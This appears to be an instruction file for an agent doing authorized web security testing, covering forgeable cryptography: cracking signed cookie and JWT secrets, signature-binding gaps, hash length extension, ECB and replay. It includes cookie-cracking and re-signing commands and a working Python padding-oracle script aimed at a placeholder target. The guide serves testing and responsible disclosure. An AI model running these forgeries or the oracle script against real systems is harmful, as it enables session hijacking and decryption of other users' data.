---
name: cryptographic_failures
description: Web-facing cryptography that breaks — guessable signing secrets, signatures that do not cover what matters, hash length extension, CBC padding oracles, reused nonces and reusable signatures — found from the outside and proved by forging a value the server accepts
---

# Cryptographic Failures

The paid reports are not about cipher suites. They are about tokens and
signatures an attacker can **forge**: a session cookie signed with `N/A`, a
redirect signature that is `md5(secret + url)`, an API HMAC that signs the
nonce but not the endpoint or body, encrypted blobs with no integrity check.
The proof is always the same: produce a value the server accepts that you
should not have been able to produce.

## Attack surface

| Artefact | Look for |
|---|---|
| Signed session cookies (Flask `session`, Django `sessionid` signed cookies, Express `cookie-session`, Rails `_session`, Laravel) | weak or default secret → forge any user |
| JWTs (HS256) | weak secret, `alg` confusion (see `authentication_jwt`) |
| Signed URLs (redirects, downloads, image proxies, unsubscribe links) | `hash(secret + data)` → length extension; signature not bound to all parameters; duplicate parameters |
| API request signing (HMAC headers) | which parts are signed: method? path? body? query order? timestamp? |
| Encrypted tokens/blobs in parameters or cookies | CBC without MAC → padding oracle; ECB → block shuffling; static IV |
| Reset, invite, unsubscribe tokens | predictable or reused (see `insecure_randomness`) |
| Webhook signatures | verification optional, timing-unsafe compare, signature over the wrong bytes |

## Detection — probe and signal

| Probe | Vulnerable signal |
|---|---|
| Known/default framework keys first: `badsecrets <cookie-or-token>` offline, or `badsecrets -u https://target/` (Flask, Django, Rails, Laravel `APP_KEY`, Express, Symfony, ASP.NET `__VIEWSTATE`/machineKey, Telerik, JWT) | key identified → forge |
| Crack signed cookies/JWTs offline against wordlists: `badsecrets` first (installed, many frameworks), then `flask-unsign` (`pip install flask-unsign`) `--unsign --cookie '<c>' --no-literal-eval` (built-in list) or `--wordlist /opt/wordlists/passwords/jwt-secrets.txt`; JWT with `jwt_tool -C` or `john --format=HMAC-SHA256` | secret recovered → re-sign a cookie as another user (`flask-unsign --sign --cookie "{'user_id': <B>}" --secret '<s>'`) and the server accepts it |
| Change one parameter not obviously covered by a signature (path, method, body, duplicate param, parameter order) | request still accepted → the signature does not bind it |
| For `h(secret‖msg)` style signatures (MD5/SHA-1/SHA-256, not HMAC): length extension appending `&url=...` | extended message + forged hash accepted. No extension tool in the sandbox: write it in Python (pure-Python hash seeded with the known digest as its state, message length = guessed secret length + data + padding; loop secret lengths 8–64) |
| Flip bytes in the last block of an encrypted parameter | distinct errors for padding vs. content (padding oracle) |
| Swap or repeat 16-byte blocks of an encrypted token | structured change in the decrypted result (ECB) |
| Replay a signed request or signature on different content | accepted: no nonce/timestamp binding |
| Two tokens issued close together | shared prefixes, timestamps, counters |

Crack offline only, against values you obtained legitimately; never brute-force a live endpoint.

### Padding oracle — decrypt one block of your own token

No padbuster in the sandbox. First find the oracle: flip the last byte of the
second-to-last block and compare responses (a padding error vs a
decrypted-garbage error vs success). Then, at low rate:

```python
import requests, base64
BS = 16
def oracle(tok: bytes) -> bool:            # True when the server accepts the padding
    r = requests.get("https://target/item", params={"t": base64.b64encode(tok).decode()}, timeout=15)
    return "Padding" not in r.text          # replace with the signal you found
def decrypt_block(prev: bytes, blk: bytes) -> bytes:
    inter = bytearray(BS)
    for pad in range(1, BS + 1):
        for g in range(256):
            fake = bytearray(BS)
            for j in range(1, pad): fake[-j] = inter[-j] ^ pad
            fake[-pad] = g
            if not oracle(bytes(fake) + blk): continue
            if pad == 1:                    # rule out an accidental \x02\x02 ending
                fake[-2] ^= 1
                if not oracle(bytes(fake) + blk): continue
            inter[-pad] = g ^ pad; break
    return bytes(i ^ p for i, p in zip(inter, prev))
ct = base64.b64decode("<your token>")
print(decrypt_block(ct[-2*BS:-BS], ct[-BS:]))  # last block of plaintext
```

Up to 4,096 requests per block: decrypt one block of a token you own and
stop. The same intermediate bytes let you forge a block (`inter XOR wanted`):
that is the escalation to describe, not to run across the whole token.

## Proof standard

- The forged artefact and the server accepting it: a cookie signed with the
  recovered secret logging you in as your *second* test account, an extended
  URL passing validation, a modified signed request executing.
- How the secret was obtained (wordlist hit, default value) without publishing
  it in full when it is a production secret.
- For padding oracles: decrypt or forge one value you own; do not run a full
  key recovery against production.

## Anti-patterns

- "Uses SHA-1/MD5" or "TLS 1.0 enabled" with no forgery — informational.
- Reporting a JWT's readable payload as a leak (it is only encoded).
- Running online brute force against a signing endpoint.
- Cracking a secret and then using it on other users' accounts.
